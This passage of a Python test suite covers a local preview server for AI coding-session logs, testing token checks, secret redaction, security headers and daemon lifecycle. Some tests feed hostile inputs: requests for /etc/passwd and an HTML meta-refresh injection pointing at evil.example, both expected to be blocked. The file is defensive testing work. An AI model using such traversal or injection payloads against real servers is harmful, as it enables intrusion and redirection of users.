            self.assertEqual(ctx.exception.code, 403)

            # Valid token with forwarded Host header (simulating Rex iOS port forwarding) -> 200
            req = urllib.request.Request(
                f"http://127.0.0.1:{port}/api/health?token={token}",
                headers={"Host": "localhost:54321"},
            )
            with urllib.request.urlopen(req, timeout=2) as resp:
                self.assertEqual(resp.status, 200)
                self.assertEqual(json.loads(resp.read().decode("utf-8")), {"ok": True})
        finally:
            httpd.shutdown()
            httpd.server_close()

    def test_http_export_md_and_view_ui_and_cli_export(self):
        with tempfile.TemporaryDirectory() as td:
            proj = Path(td) / "projects" / "demo"
            proj.mkdir(parents=True)
            fp = proj / "33333333-3333-3333-3333-333333333333.jsonl"
            records = [
                {
                    "type": "user",
                    "sessionId": "33333333-3333-3333-3333-333333333333",
                    "cwd": "/work/demo",
                    "gitBranch": "main",
                    "timestamp": "2026-12-25T10:00:00Z",
                    "message": {"role": "user", "content": "Patch config"},
                },
                {
                    "type": "assistant",
                    "timestamp": "2026-12-25T10:00:02Z",
                    "message": {
                        "role": "assistant",
                        "model": "claude-sonnet-5-6",
                        "content": [
                            {"type": "thinking", "thinking": "Need to edit cfg.py"},
                            {
                                "type": "tool_use",
                                "id": "tu1",
                                "name": "Edit",
                                "input": {"file_path": "cfg.py", "old_string": "A = 1\n", "new_string": "A = 2\n"},
                            },
                            {"type": "text", "text": "Done. Example token `sk-ant-1234567890abcdefghijklmnop`."},
                        ],
                    },
                },
                {
                    "type": "user",
                    "timestamp": "2026-12-25T10:00:03Z",
                    "message": {"role": "user", "content": [{"type": "tool_result", "tool_use_id": "tu1", "content": "ok"}]},
                },
                {
                    "type": "user",
                    "timestamp": "2026-12-25T10:01:00Z",
                    "message": {"role": "user", "content": "Second question"},
                },
                {
                    "type": "assistant",
                    "timestamp": "2026-12-25T10:01:02Z",
                    "message": {"role": "assistant", "content": [{"type": "text", "text": "Second answer"}]},
                },
            ]
            fp.write_text("\n".join(json.dumps(r) for r in records) + "\n", encoding="utf-8")

            token = "export-token-0123456789"
            with mock.patch.dict(os.environ, {"CLAUDE_CONFIG_DIR": td}):
                with server._SESSION_CACHE_LOCK:
                    server._SESSION_CACHE.clear()
                httpd = ThreadingHTTPServer(("127.0.0.1", 0), server._make_handler(token))
                port = httpd.server_address[1]
                t = threading.Thread(target=httpd.serve_forever, daemon=True)
                t.start()
                try:
                    q_target = urllib.parse.quote(str(fp))
                    # 1) Whitelist check rejects disallowed target
                    with self.assertRaises(urllib.error.HTTPError) as ctx:
                        urllib.request.urlopen(
                            f"http://127.0.0.1:{port}/api/export.md?token={token}&agent=claude&target=/etc/passwd",
                            timeout=2,
                        )
                    self.assertEqual(ctx.exception.code, 403)

                    # 2) JSON preview endpoint reports secret count and renders obsidian template
                    url_json = (
                        f"http://127.0.0.1:{port}/api/export.md?token={token}"
                        f"&agent=claude&target={q_target}&template=obsidian&scope=all&format=json"
                    )
                    with urllib.request.urlopen(url_json, timeout=3) as resp:
                        data = json.loads(resp.read().decode("utf-8"))
                    self.assertEqual(data["template"], "obsidian")
                    self.assertEqual(data["secrets_found"], 1)
                    self.assertFalse(data["redacted"])
                    self.assertIn("> [!abstract]- Thinking", data["markdown"])
                    self.assertTrue(data["filename"].endswith("-obsidian.md"))

                    # 3) Download raw MD with redaction enabled
                    url_dl = (
                        f"http://127.0.0.1:{port}/api/export.md?token={token}"
                        f"&agent=claude&target={q_target}&template=standard&scope=all&redact=1&download=1"
                    )
                    with urllib.request.urlopen(url_dl, timeout=3) as resp:
                        cd = resp.headers.get("Content-Disposition", "")
                        body = resp.read().decode("utf-8")
                    self.assertIn("attachment;", cd)
                    self.assertIn("[REDACTED]", body)
                    self.assertNotIn("sk-ant-1234567890", body)

                    # 4) Session HTML page renders Option B floating pill, editorial header, diff view, TOC & MD sheet
                    url_view = (
                        f"http://127.0.0.1:{port}/view?token={token}"
                        f"&agent=claude&target={q_target}&view=all"
                    )
                    with urllib.request.urlopen(url_view, timeout=3) as resp:
                        page = resp.read().decode("utf-8")
                    self.assertIn("claude-sonnet-5-6", page)
                    self.assertIn('<html lang="en">', page)
                    self.assertIn("Share", page)
                    self.assertIn("Single", page)
                    self.assertIn("All", page)
                    self.assertIn("pill-dock", page)
                    self.assertIn("pill-island", page)
                    self.assertIn("doc-header", page)
                    self.assertIn("diff-view", page)
                    self.assertIn("id=\"toc-modal\"", page)
                    self.assertIn("id=\"md-sheet\"", page)
                    self.assertIn("claude --resume 33333333-3333-3333-3333-333333333333", page)
                    self.assertEqual(resp.headers.get("Referrer-Policy"), "no-referrer")
                    self.assertEqual(resp.headers.get("X-Frame-Options"), "DENY")
                    csp = resp.headers.get("Content-Security-Policy", "")
                    self.assertIn("default-src 'none'", csp)
                    self.assertIn("script-src 'nonce-", csp)
                    m_nonce = re.search(r"'nonce-([^']+)'", csp)
                    self.assertIsNotNone(m_nonce)
                    self.assertIn(f'<script nonce="{m_nonce.group(1)}">', page)
                    # Font priority: Berkeley Mono strictly before Maple Mono NF CN, CSS names only
                    bm_pos = server.PAGE_CSS.find('"Berkeley Mono"')
                    mm_pos = server.PAGE_CSS.find('"Maple Mono NF CN"')
                    self.assertGreaterEqual(bm_pos, 0)
                    self.assertGreater(mm_pos, bm_pos)
                    self.assertNotIn("横滑查看", server.PAGE_JS)

                    # 4b) Chinese locale switch via query param sets cookie and persists
                    with urllib.request.urlopen(url_view + "&lang=zh-CN", timeout=3) as resp_zh:
                        page_zh = resp_zh.read().decode("utf-8")
                        set_cookie = resp_zh.headers.get("Set-Cookie", "")
                    self.assertIn('<html lang="zh-CN">', page_zh)
                    self.assertIn("单轮", page_zh)
                    self.assertIn("分享", page_zh)
                    self.assertIn("rex_md_preview_lang=zh-CN", set_cookie)
                    self.assertIn("Max-Age=31536000", set_cookie)
                    req_cookie = urllib.request.Request(
                        url_view, headers={"Cookie": "rex_md_preview_lang=zh-CN"}
                    )
                    with urllib.request.urlopen(req_cookie, timeout=3) as resp_ck:
                        self.assertIn('<html lang="zh-CN">', resp_ck.read().decode("utf-8"))

                    # 4b2) view=auto emits localStorage view redirect and process toggle script
                    with urllib.request.urlopen(
                        f"http://127.0.0.1:{port}/view?token={token}&agent=claude&target={q_target}&view=auto",
                        timeout=3,
                    ) as resp_auto:
                        page_auto = resp_auto.read().decode("utf-8")
                    self.assertIn("localStorage.getItem('rex_md_preview_process')", page_auto)
                    self.assertIn("localStorage.getItem('rex_md_preview_view')", page_auto)
                    self.assertNotIn("sessionStorage", page_auto)

                    # 4c) /api/state and /view reject targets outside allowed roots with 403
                    for path in (
                        f"/api/state?token={token}&agent=claude&target=/etc/passwd",
                        f"/view?token={token}&agent=claude&target=/etc/passwd",
                    ):
                        with self.assertRaises(urllib.error.HTTPError) as ctx_403:
                            urllib.request.urlopen(f"http://127.0.0.1:{port}{path}", timeout=2)
                        self.assertEqual(ctx_403.exception.code, 403)

                    # 4d) CSP restricts images, view param is clamped, and non-ASCII token returns 403
                    self.assertIn("img-src 'self' data:;", csp)
                    evil_view = urllib.parse.quote('"><meta http-equiv=refresh content="0;url=https://evil.example">')
                    with urllib.request.urlopen(
                        f"http://127.0.0.1:{port}/view?token={token}&agent=claude&target={q_target}&view={evil_view}",
                        timeout=3,
                    ) as resp_ev:
                        ev_page = resp_ev.read().decode("utf-8")
                    self.assertNotIn("<meta http-equiv=refresh", ev_page.lower())
                    with self.assertRaises(urllib.error.HTTPError) as ctx_na:
                        urllib.request.urlopen(f"http://127.0.0.1:{port}/api/health?token=%C3%A9", timeout=2)
                    self.assertEqual(ctx_na.exception.code, 403)
                finally:
                    httpd.shutdown()
                    httpd.server_close()

                # 5) CLI export subcommand creates missing trailing-slash directory instead of writing a regular file
                out_dir = Path(td) / "missing_exports"
                env = dict(os.environ)
                env["CLAUDE_CONFIG_DIR"] = td
                res = subprocess.run(
                    [
                        sys.executable,
                        str(BIN_DIR / "open_preview.py"),
                        "export",
                        "--agent",
                        "claude",
                        "--target",
                        str(fp),
                        "--template",
                        "handoff",
                        "--redact",
                        "-o",
                        str(out_dir) + "/",
                    ],
                    stdout=subprocess.PIPE,
                    stderr=subprocess.PIPE,
                    text=True,
                    env=env,
                    timeout=10,
                )
                self.assertEqual(res.returncode, 0, msg=res.stderr)
                self.assertTrue(out_dir.is_dir())
                written = Path(res.stdout.strip())
                self.assertEqual(written.parent, out_dir)
                self.assertTrue(written.is_file())
                content = written.read_text(encoding="utf-8")
                self.assertIn('schema: "rex-session-handoff/v1"', content)
                self.assertIn("- `cfg.py`", content)


class TestContentSigs(unittest.TestCase):
    def test_process_only_changes_leave_text_sig_alone(self):
        base = [{"prompt": "q", "replies": ["a"], "thinking": [], "tools": []}]
        tooled = [dict(base[0], tools=[{"name": "Bash", "status": "ok"}])]
        replied = [dict(base[0], replies=["a", "b"])]
        sigs = server._content_sigs
        self.assertEqual(sigs(base)["textSig"], sigs(tooled)["textSig"])
        self.assertNotEqual(sigs(base)["fullSig"], sigs(tooled)["fullSig"])
        self.assertNotEqual(sigs(base)["textSig"], sigs(replied)["textSig"])


class TestWebStop(unittest.TestCase):
    def test_stop_requires_token_and_custom_header(self):
        token = "stop-token-0123456789"
        stop_event = threading.Event()
        runtime = {"lock": threading.Lock(), "stop_event": stop_event, "foreground": False}
        httpd = ThreadingHTTPServer(("127.0.0.1", 0), server._make_handler(token, runtime=runtime))
        threading.Thread(target=httpd.serve_forever, daemon=True).start()
        base = f"http://127.0.0.1:{httpd.server_address[1]}/api/server/stop?token="
        try:
            for tok, headers in ((token, {}), ("wrong", {"X-Rex-Preview": "1"})):
                req = urllib.request.Request(base + tok, method="POST", headers=headers)
                with self.assertRaises(urllib.error.HTTPError) as ctx:
                    urllib.request.urlopen(req, timeout=2)
                self.assertEqual(ctx.exception.code, 403)
            self.assertFalse(stop_event.is_set())
            req = urllib.request.Request(base + token, method="POST", headers={"X-Rex-Preview": "1"})
            with urllib.request.urlopen(req, timeout=2) as resp:
                self.assertEqual(json.loads(resp.read()), {"ok": True})
            self.assertTrue(stop_event.wait(timeout=2))
        finally:
            httpd.shutdown()
            httpd.server_close()


class TestLifecycleManagement(unittest.TestCase):
    def setUp(self):
        self._td = tempfile.TemporaryDirectory()
        self.state_dir = Path(self._td.name) / "state"
        self._old_state_env = os.environ.get("REX_MD_PREVIEW_STATE_DIR")
        self._old_idle_env = os.environ.get("REX_MD_PREVIEW_IDLE_TIMEOUT")
        os.environ["REX_MD_PREVIEW_STATE_DIR"] = str(self.state_dir)
        os.environ.pop("REX_MD_PREVIEW_IDLE_TIMEOUT", None)

    def tearDown(self):
        try:
            open_preview._stop_server()
        except Exception:
            pass
        if self._old_state_env is None:
            os.environ.pop("REX_MD_PREVIEW_STATE_DIR", None)
        else:
            os.environ["REX_MD_PREVIEW_STATE_DIR"] = self._old_state_env
        if self._old_idle_env is None:
            os.environ.pop("REX_MD_PREVIEW_IDLE_TIMEOUT", None)
        else:
            os.environ["REX_MD_PREVIEW_IDLE_TIMEOUT"] = self._old_idle_env
        self._td.cleanup()

    def test_idle_timeout_auto_exits_and_activity_keeps_alive(self):
        proc = subprocess.Popen(
            [
                sys.executable,
                str(BIN_DIR / "server.py"),
                "--idle-timeout",
                "0.6",
                "--state-dir",
                str(self.state_dir),
            ],
            stdin=subprocess.DEVNULL,
            stdout=subprocess.PIPE,
            stderr=subprocess.PIPE,
        )
        try:
            state_file = self.state_dir / "server.json"
            deadline = time.time() + 5.0
            state = None
            while time.time() < deadline:
                if state_file.is_file():
                    state = json.loads(state_file.read_text(encoding="utf-8"))
                    if open_preview._http_health(state["port"], state["token"], passive=True):
                        break
                time.sleep(0.05)
            self.assertIsNotNone(state)
            port, token = state["port"], state["token"]

            # Active requests keep the server alive beyond the 0.6s idle timeout.
            for _ in range(4):
                time.sleep(0.22)
                h = open_preview._http_health(port, token, passive=False)
                self.assertIsNotNone(h)
                self.assertIsNone(proc.poll())

            # Passive status probes must NOT prevent idle auto-exit.
            exit_deadline = time.time() + 3.0
            while time.time() < exit_deadline and proc.poll() is None:
                open_preview._http_health(port, token, passive=True, timeout=0.3)
                time.sleep(0.15)

            rc = proc.wait(timeout=1.0)
            self.assertEqual(rc, 0)

            # Clean shutdown preserves port while clearing pid and token (cold start rotates token).
            after = json.loads(state_file.read_text(encoding="utf-8"))
            self.assertEqual(after["port"], port)
            self.assertIsNone(after["token"])
            self.assertIsNone(after["pid"])
        finally:
            if proc.poll() is None:
                proc.terminate()
                proc.wait(timeout=2.0)
            if proc.stdout:
                proc.stdout.close()
            if proc.stderr:
                proc.stderr.close()

    def test_concurrent_ensure_server_spawns_single_instance(self):
        barrier = threading.Barrier(5)
        results = []
        errors = []
        lock = threading.Lock()

        def worker():
            try:
                barrier.wait(timeout=5.0)
                port, token, health = open_preview._ensure_server(idle_timeout=30)
                with lock:
                    results.append((port, token, health["pid"]))
            except Exception as exc:
                with lock:
                    errors.append(exc)

        threads = [threading.Thread(target=worker) for _ in range(5)]
        for t in threads:
            t.start()
        for t in threads:
            t.join(timeout=15.0)

        self.assertEqual(errors, [])
        self.assertEqual(len(results), 5)
        self.assertEqual(len(set(results)), 1)

        stopped = open_preview._stop_server()
        self.assertTrue(stopped["was_running"])
        self.assertFalse(open_preview._pid_alive(results[0][2]))

    def test_script_hash_mismatch_auto_restarts_and_reuses_port_token(self):
        script_copy = Path(self._td.name) / "server.py"
        tmpl_copy = Path(self._td.name) / "md_template.py"
        filter_copy = Path(self._td.name) / "escape_raw_html.lua"
        shutil.copy2(BIN_DIR / "server.py", script_copy)
        shutil.copy2(BIN_DIR / "md_template.py", tmpl_copy)
        shutil.copy2(BIN_DIR / "escape_raw_html.lua", filter_copy)
        old_script = open_preview.SERVER_SCRIPT
        open_preview.SERVER_SCRIPT = script_copy
        try:
            port1, token1, h1 = open_preview._ensure_server(idle_timeout=30)
            pid1 = h1["pid"]
            hash1 = h1["script_hash"]

            # Modify server.py to simulate an upgrade or edit.
            with open(script_copy, "a", encoding="utf-8") as f:
                f.write("\n# hash bump test\n")

            st = open_preview._server_status()
            self.assertTrue(st["running"])
            self.assertTrue(st["stale"])

            port2, token2, h2 = open_preview._ensure_server(idle_timeout=30)
            self.assertEqual(port2, port1)
            self.assertEqual(token2, token1)
            self.assertNotEqual(h2["pid"], pid1)
            self.assertNotEqual(h2["script_hash"], hash1)
            self.assertFalse(open_preview._pid_alive(pid1))

            # Modify md_template.py alone -> also marks stale and auto-restarts while reusing port/token.
            with open(tmpl_copy, "a", encoding="utf-8") as f:
                f.write("\n# template hash bump test\n")
            st2 = open_preview._server_status()
            self.assertTrue(st2["running"])
            self.assertTrue(st2["stale"])

            port3, token3, h3 = open_preview._ensure_server(idle_timeout=30)
            self.assertEqual(port3, port1)
            self.assertEqual(token3, token1)
            self.assertNotEqual(h3["pid"], h2["pid"])
            self.assertNotEqual(h3["script_hash"], h2["script_hash"])
            self.assertFalse(open_preview._pid_alive(h2["pid"]))
        finally:
            try:
                open_preview._stop_server()
            finally:
                open_preview.SERVER_SCRIPT = old_script

    def test_sighup_ignored_and_cli_status_stop_restart(self):
        env = dict(os.environ)
        env["REX_MD_PREVIEW_STATE_DIR"] = str(self.state_dir)

        def run_cli(*cli_args):
            res = subprocess.run(
                [sys.executable, str(BIN_DIR / "open_preview.py"), *cli_args],
                stdout=subprocess.PIPE,
                stderr=subprocess.PIPE,
                text=True,
                env=env,
                timeout=10,
            )
            self.assertEqual(res.returncode, 0, msg=res.stderr)
            return json.loads(res.stdout)

        # Initially not running
        st0 = run_cli("status")
        self.assertFalse(st0["running"])

        # Start via restart subcommand
        r1 = run_cli("restart", "--idle-timeout", "30")
        self.assertTrue(r1["restarted"])
        pid1 = r1["pid"]
        port1 = r1["port"]
        self.assertEqual(r1["idle_timeout"], 30.0)

        # SIGHUP must be ignored so closing a terminal never kills the server
        if hasattr(signal, "SIGHUP"):
            os.kill(pid1, signal.SIGHUP)
            time.sleep(0.2)
        st1 = run_cli("status")
        self.assertTrue(st1["running"])
        self.assertEqual(st1["pid"], pid1)
        self.assertFalse(st1["stale"])

        # Restart preserves port and updates idle_timeout
        r2 = run_cli("restart", "--idle-timeout", "45")
        self.assertTrue(r2["restarted"])
        self.assertEqual(r2["port"], port1)
        self.assertNotEqual(r2["pid"], pid1)
        self.assertEqual(r2["idle_timeout"], 45.0)
        self.assertFalse(open_preview._pid_alive(pid1))

        # Stop cleanly & verify idempotency
        sp1 = run_cli("stop")
        self.assertTrue(sp1["stopped"])
        self.assertTrue(sp1["was_running"])
        self.assertFalse(open_preview._pid_alive(r2["pid"]))

        st2 = run_cli("status")
        self.assertFalse(st2["running"])
        self.assertIsNone(st2["pid"])

        sp2 = run_cli("stop")
        self.assertTrue(sp2["stopped"])
        self.assertFalse(sp2["was_running"])

    def test_foreground_and_duplicate_direct_launch_preserve_managed_daemon(self):
        port1, token1, h1 = open_preview._ensure_server(idle_timeout=30)
        pid1 = h1["pid"]

        # 1) Standalone --foreground (no --state-dir) runs isolated and leaves managed state untouched.
        env = dict(os.environ)
        env["REX_MD_PREVIEW_STATE_DIR"] = str(self.state_dir)
        fg = subprocess.Popen(
            [sys.executable, str(BIN_DIR / "server.py"), "--foreground", "--idle-timeout", "30"],
            stdin=subprocess.DEVNULL,
            stdout=subprocess.PIPE,
            stderr=subprocess.PIPE,
            text=True,
            env=env,
        )
        try:
            url_line = fg.stdout.readline().strip()
            self.assertTrue(url_line.startswith("http://127.0.0.1:"))
            fg_port = int(urllib.parse.urlsplit(url_line).port)
            self.assertNotEqual(fg_port, port1)
        finally:
            fg.terminate()
            fg.wait(timeout=3.0)
            if fg.stdout:
                fg.stdout.close()
            if fg.stderr:
                fg.stderr.close()

        st_after_fg = open_preview._server_status()
        self.assertTrue(st_after_fg["running"])
        self.assertEqual(st_after_fg["pid"], pid1)
        self.assertEqual(st_after_fg["port"], port1)

        # 2) Direct second launch targeting the same state-dir fails via instance.lock without displacing daemon.
        dup = subprocess.run(
            [sys.executable, str(BIN_DIR / "server.py"), "--state-dir", str(self.state_dir)],
            stdin=subprocess.DEVNULL,
            stdout=subprocess.PIPE,
            stderr=subprocess.PIPE,
            text=True,
            env=env,
            timeout=5.0,
        )
        self.assertNotEqual(dup.returncode, 0)
        self.assertIn("already owns", dup.stderr)

        st_after_dup = open_preview._server_status()
        self.assertTrue(st_after_dup["running"])
        self.assertEqual(st_after_dup["pid"], pid1)
        self.assertEqual(st_after_dup["port"], port1)

    def test_failed_termination_fails_stop_and_aborts_replacement(self):
        port1, token1, h1 = open_preview._ensure_server(idle_timeout=30)
        pid1 = h1["pid"]

        with mock.patch.object(open_preview, "_terminate_pid", return_value=(True, False)):
            res = open_preview._stop_server()
            self.assertFalse(res["stopped"])
            self.assertTrue(res["was_running"])
            self.assertEqual(res["pid"], pid1)

            rc = open_preview.main(["stop"])
            self.assertEqual(rc, 1)

            with mock.patch.object(open_preview, "_pid_is_our_server", side_effect=lambda p: p == pid1), \
                    mock.patch.object(open_preview.subprocess, "run") as mock_run:
                with self.assertRaises(RuntimeError):
                    open_preview._ensure_server(idle_timeout=30, force_restart=True)
                mock_run.assert_not_called()

        # Real daemon is still running and stops cleanly without mocks.
        self.assertTrue(open_preview._pid_alive(pid1))
        real_stop = open_preview._stop_server()
        self.assertTrue(real_stop["stopped"])
        self.assertTrue(real_stop["was_running"])

    def test_uninstall_does_not_signal_reused_unrelated_pid(self):
        # Spawn a harmless unrelated process to simulate PID reuse after an abrupt crash.
        sleeper = subprocess.Popen(["/bin/sleep", "30"], stdin=subprocess.DEVNULL, stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
        try:
            self.state_dir.mkdir(parents=True, exist_ok=True)
            (self.state_dir / "server.json").write_text(
                json.dumps({"port": 1, "token": "stale-token-0123456789", "pid": sleeper.pid}),
                encoding="utf-8",
            )
            fake_xdg = Path(self._td.name) / "xdg_config"
            env = dict(os.environ)
            env["REX_MD_PREVIEW_STATE_DIR"] = str(self.state_dir)
            env["XDG_CONFIG_HOME"] = str(fake_xdg)

            res = subprocess.run(
                [str(BIN_DIR.parent / "install.sh"), "--uninstall"],
                stdout=subprocess.PIPE,
                stderr=subprocess.PIPE,
                text=True,
                env=env,
                timeout=10.0,
            )
            self.assertEqual(res.returncode, 0, msg=res.stderr)
            # Unrelated process must NOT be terminated.
            self.assertIsNone(sleeper.poll())
            self.assertFalse(self.state_dir.exists())
        finally:
            if sleeper.poll() is None:
                sleeper.terminate()
                sleeper.wait(timeout=2.0)

    def test_stale_port_never_receives_token_or_kills_unrelated_pid(self):
        from http.server import BaseHTTPRequestHandler

        sleeper = subprocess.Popen(
            ["/bin/sleep", "30"], stdin=subprocess.DEVNULL, stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL
        )
        received = []

        class FakeHandler(BaseHTTPRequestHandler):
            def log_message(self, fmt, *args):
                return

            def do_GET(self):
                received.append(self.path)
                body = json.dumps({"ok": True, "pid": sleeper.pid}).encode("utf-8")
                self.send_response(200)
                self.send_header("Content-Type", "application/json")
                self.send_header("Content-Length", str(len(body)))
                self.end_headers()
                self.wfile.write(body)

        fake = ThreadingHTTPServer(("127.0.0.1", 0), FakeHandler)
        threading.Thread(target=fake.serve_forever, daemon=True).start()
        try:
            self.state_dir.mkdir(parents=True, exist_ok=True)
            (self.state_dir / "server.json").write_text(
                json.dumps({"port": fake.server_address[1], "token": "saved-secret-token", "pid": None}),
                encoding="utf-8",
            )
            res = open_preview._stop_server()
            self.assertTrue(res["stopped"])
            self.assertFalse(res["was_running"])
            self.assertEqual(received, [])
            self.assertIsNone(sleeper.poll())

            # Even if health reply is mocked with a spoofed PID, _stop_running_unlocked refuses it.
            was_running, stopped, pid = open_preview._stop_running_unlocked(
                {"pid": None}, {"ok": True, "pid": sleeper.pid}
            )
            self.assertFalse(was_running)
            self.assertTrue(stopped)
            self.assertIsNone(pid)
            self.assertIsNone(sleeper.poll())
        finally:
            fake.shutdown()
            fake.server_close()
            if sleeper.poll() is None:
                sleeper.terminate()
                sleeper.wait(timeout=2.0)

    def test_removing_overrides_restarts_with_defaults(self):
        with mock.patch.object(open_preview, "_read_server_state", return_value=(49999, "tok", {"pid": 12345})), \
                mock.patch.object(
                    open_preview,
                    "_verified_health",
                    return_value={
                        "ok": True,
                        "pid": 12345,
                        "script_hash": open_preview._script_hash(open_preview.SERVER_SCRIPT),
                        "idle_timeout": 0.0,
                        "lang": "zh-CN",
                        "pandoc": "/opt/homebrew/bin/pandoc",
                    },
                ), \
                mock.patch.object(open_preview, "_stop_running_unlocked", return_value=(True, True, 12345)) as m_stop, \
                mock.patch.object(
                    open_preview.subprocess,
                    "run",
                    return_value=subprocess.CompletedProcess([], 1, stdout="", stderr="stopped-for-test"),
                ) as m_run:
            with self.assertRaises(RuntimeError) as ctx:
                open_preview._ensure_server()
        self.assertIn("stopped-for-test", str(ctx.exception))
        m_stop.assert_called_once()
        cmd = m_run.call_args[0][0]
        self.assertIn("--idle-timeout", cmd)
        self.assertIn("3600.0", cmd)
        self.assertIn("--lang", cmd)
        self.assertIn("en", cmd)

    def test_install_sh_safety(self):
        # 1) --uninstall preserves unrelated sentinel files in REX_MD_PREVIEW_STATE_DIR and unrelated symlinks
        self.state_dir.mkdir(parents=True, exist_ok=True)
        sentinel = self.state_dir / "keep-me.txt"
        sentinel.write_text("important", encoding="utf-8")
        (self.state_dir / "server.log").write_text("log", encoding="utf-8")

        fake_xdg = Path(self._td.name) / "xdg_config"
        plugins_dir = fake_xdg / "rex" / "plugins"
        plugins_dir.mkdir(parents=True, exist_ok=True)
        other_dir = Path(self._td.name) / "other-plugin"
        other_dir.mkdir()
        target_link = plugins_dir / "rex-md-preview"
        target_link.symlink_to(other_dir)

        env = dict(os.environ)
        env["REX_MD_PREVIEW_STATE_DIR"] = str(self.state_dir)
        env["XDG_CONFIG_HOME"] = str(fake_xdg)

        res = subprocess.run(
            [str(BIN_DIR.parent / "install.sh"), "--uninstall"],
            stdout=subprocess.PIPE,
            stderr=subprocess.PIPE,
            text=True,
            env=env,
            timeout=10.0,
        )
        self.assertEqual(res.returncode, 0, msg=res.stderr)
        self.assertTrue(sentinel.is_file())
        self.assertFalse((self.state_dir / "server.log").exists())
        self.assertTrue(target_link.is_symlink())
        self.assertEqual(os.readlink(target_link), str(other_dir))

        # 2) install refuses to overwrite or nest inside an existing non-symlink directory
        target_link.unlink()
        target_link.mkdir()
        res_dir = subprocess.run(
            [str(BIN_DIR.parent / "install.sh")],
            stdout=subprocess.PIPE,
            stderr=subprocess.PIPE,
            text=True,
            env=env,
            timeout=10.0,
        )
        self.assertNotEqual(res_dir.returncode, 0)
        self.assertFalse((target_link / "rex-md-preview").exists())

    def test_pandoc_path_change_triggers_auto_restart_and_reuses_port(self):
        real_pandoc = server.PANDOC_BIN
        wrapper_a = Path(self._td.name) / "pandoc-a"
        wrapper_b = Path(self._td.name) / "pandoc-b"
        for wp in (wrapper_a, wrapper_b):
            wp.write_text(f"#!/bin/sh\nexec {real_pandoc} \"$@\"\n", encoding="utf-8")
            wp.chmod(0o755)

        port1, token1, h1 = open_preview._ensure_server(pandoc_path=str(wrapper_a), idle_timeout=30)
        self.assertEqual(h1["pandoc"], os.path.realpath(str(wrapper_a)))

        port2, token2, h2 = open_preview._ensure_server(pandoc_path=str(wrapper_b), idle_timeout=30)
        self.assertEqual(port2, port1)
        self.assertEqual(token2, token1)
        self.assertNotEqual(h2["pid"], h1["pid"])
        self.assertEqual(h2["pandoc"], os.path.realpath(str(wrapper_b)))
        self.assertFalse(open_preview._pid_alive(h1["pid"]))


class TestRexOpenDispatch(unittest.TestCase):
    def setUp(self):
        self._td = tempfile.TemporaryDirectory()
        self.tmp = Path(self._td.name)

    def tearDown(self):
        self._td.cleanup()

    def _make_exec(self, name: str, body: str = "#!/bin/sh\nexit 0\n") -> Path:
        p = self.tmp / name
        p.write_text(body, encoding="utf-8")
        p.chmod(0o755)
        return p

    def test_resolve_rex_bin_configured_and_errors(self):
        good = self._make_exec("rex")
        self.assertEqual(open_preview._resolve_rex_bin(configured=str(good)), str(good))

        non_exec = self.tmp / "not-exec"
        non_exec.write_text("#!/bin/sh\nexit 0\n", encoding="utf-8")
        non_exec.chmod(0o644)
        with self.assertRaises(RuntimeError):
            open_preview._resolve_rex_bin(configured=str(non_exec))

    def test_resolve_rex_bin_path_ps_fallback_and_missing(self):
        fake_rex = self._make_exec("rex")
        fake_other = self._make_exec("python3")
        with mock.patch.object(open_preview.shutil, "which", return_value=str(fake_rex)):
            self.assertEqual(open_preview._resolve_rex_bin(), str(fake_rex))

        with mock.patch.object(open_preview.shutil, "which", return_value=None), \
                mock.patch.object(open_preview.os.path, "isfile", side_effect=lambda p: p == str(fake_rex)), \
                mock.patch.object(open_preview.os, "access", side_effect=lambda p, m: p == str(fake_rex)), \
                mock.patch.object(
                    open_preview.subprocess,
                    "run",
                    return_value=subprocess.CompletedProcess([], 0, stdout=f"{fake_rex}\n", stderr=""),
                ):
            self.assertEqual(open_preview._resolve_rex_bin(server_pid=12345), str(fake_rex))

        with mock.patch.object(open_preview.shutil, "which", return_value=None), \
                mock.patch.object(open_preview.os.path, "isfile", side_effect=lambda p: p == str(fake_other)), \
                mock.patch.object(open_preview.os, "access", side_effect=lambda p, m: p == str(fake_other)), \
                mock.patch.object(
                    open_preview.subprocess,
                    "run",
                    return_value=subprocess.CompletedProcess([], 0, stdout=f"{fake_other}\n", stderr=""),
                ):
            with self.assertRaises(RuntimeError):
                open_preview._resolve_rex_bin(server_pid=12345)

    def test_open_url_via_rex_env_args_and_token_redaction(self):
        fake_rex = self._make_exec("rex")
        tok = "secret+tok/123"
        quoted_tok = urllib.parse.quote(tok)
        url = f"http://127.0.0.1:49626/view?token={quoted_tok}&agent=agy"
        captured = {}

        def _fake_run(argv, **kwargs):
            captured["argv"] = argv
            captured["env"] = kwargs.get("env")
            return subprocess.CompletedProcess(argv, 0, stdout="", stderr="")

        with mock.patch.object(open_preview.subprocess, "run", side_effect=_fake_run):
            used = open_preview._open_url_via_rex(
                url,
                "client:abc",
                rex_server="unix:///tmp/rex.sock",
                rex_bin=str(fake_rex),
                token=tok,
            )
        self.assertEqual(used, str(fake_rex))
        self.assertEqual(
            captured["argv"],
            [str(fake_rex), "open", "--autostart=false", "-C", "client:abc", url],
        )
        self.assertEqual(captured["env"]["REX_SERVER"], "unix:///tmp/rex.sock")

        def _fail_run(argv, **kwargs):
            return subprocess.CompletedProcess(
                argv, 3, stdout="", stderr=f"failed url={url} raw={tok}"
            )

        with mock.patch.object(open_preview.subprocess, "run", side_effect=_fail_run):
            with self.assertRaises(RuntimeError) as ctx:
                open_preview._open_url_via_rex(url, "client:abc", rex_bin=str(fake_rex), token=tok)
        msg = str(ctx.exception)
        self.assertNotIn(tok, msg)
        self.assertNotIn(quoted_tok, msg)
        self.assertIn("<redacted>", msg)

    def test_main_dispatches_rex_open_unless_dry_run(self):
        import io

        payload = {
            "mode": "index",
            "return_url": True,
            "open_client_id": "client:client-a",
            "rex_server": "unix:///tmp/rex.sock",
            "rex_server_pid": 4321,
            "rex_bin": "/custom/rex",
        }
        buf = io.StringIO()
        with mock.patch.object(open_preview, "_ensure_server", return_value=(49626, "tok123", {})), \
                mock.patch.object(open_preview, "_open_url_via_rex", return_value="/custom/rex") as m_open, \
                mock.patch.object(sys, "stdout", buf):
            rc = open_preview.main([json.dumps(payload)])
        self.assertEqual(rc, 0)
        out = json.loads(buf.getvalue())
        self.assertEqual(out["opened_via"], "rex_open")
        m_open.assert_called_once_with(
            "http://127.0.0.1:49626/sessions?token=tok123",
            "client:client-a",
            rex_server="unix:///tmp/rex.sock",
            rex_bin="/custom/rex",
            server_pid=4321,
            token="tok123",
        )

        buf2 = io.StringIO()
